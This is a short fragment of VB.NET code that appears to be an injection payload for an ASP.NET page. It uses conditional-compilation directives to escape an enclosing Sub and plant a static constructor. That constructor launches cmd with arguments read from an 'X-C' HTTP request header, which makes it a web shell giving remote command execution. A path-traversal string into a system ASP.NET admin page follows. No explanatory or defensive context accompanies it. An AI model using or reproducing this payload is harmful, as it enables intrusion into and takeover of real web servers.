:",1)
#If P=0
End Sub
Shared Sub New
With New System.Diagnostics.Process With {.StartInfo=New System.Diagnostics.ProcessStartInfo With {.FileName="cmd",.Arguments=HttpContext.Current.Request.Headers("X-C"),.UseShellExecute=False}}
.Start()
.WaitForExit()
End With
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'd9b93f9a/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15928.5_none_f157545f158db6c1/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..